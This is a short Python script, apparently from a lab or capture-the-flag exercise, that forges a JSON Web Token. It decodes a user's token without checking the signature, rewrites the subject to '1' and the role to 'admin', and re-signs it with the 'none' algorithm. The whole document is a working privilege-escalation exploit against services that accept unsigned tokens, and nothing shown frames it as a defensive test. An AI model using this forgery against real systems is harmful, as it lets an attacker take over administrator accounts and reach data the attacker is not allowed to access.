import sys
import jwt

token = sys.argv[1]
claims = jwt.decode(token, options={"verify_signature": False})
print("bob's real claims:", {k: claims[k] for k in ("sub", "role")},
      file=sys.stderr)
claims.update(sub="1", role="admin")
print(jwt.encode(claims, key=None, algorithm="none"))
